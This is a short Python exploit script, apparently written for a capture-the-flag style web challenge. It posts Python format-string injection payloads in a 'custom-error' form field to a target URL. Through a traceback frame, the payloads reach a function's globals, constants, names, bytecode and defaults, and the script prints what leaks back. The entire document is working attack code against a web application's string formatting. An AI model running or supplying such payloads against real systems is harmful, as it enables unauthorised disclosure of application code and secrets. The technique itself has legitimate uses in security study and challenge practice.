import sys, urllib.request, urllib.parse
base = sys.argv[1].rstrip('/')
G = "{err.__traceback__.tb_frame.f_globals[check]"
paths = [".__code__.co_consts}", ".__code__.co_names}", ".__code__.co_varnames}", ".__globals__}", ".__code__.co_code}", ".__defaults__}", ".__kwdefaults__}"]
for p in paths:
    data = urllib.parse.urlencode({"custom-hello": "{x}", "custom-error": G + p}).encode()
    req = urllib.request.Request(base + "/?username=a", data=data, method="GET",
        headers={"Content-Type": "application/x-www-form-urlencoded"})
    try: r = urllib.request.urlopen(req)
    except urllib.error.HTTPError as e: r = e
    print(p, r.read().decode(errors="replace"), file=sys.stderr)
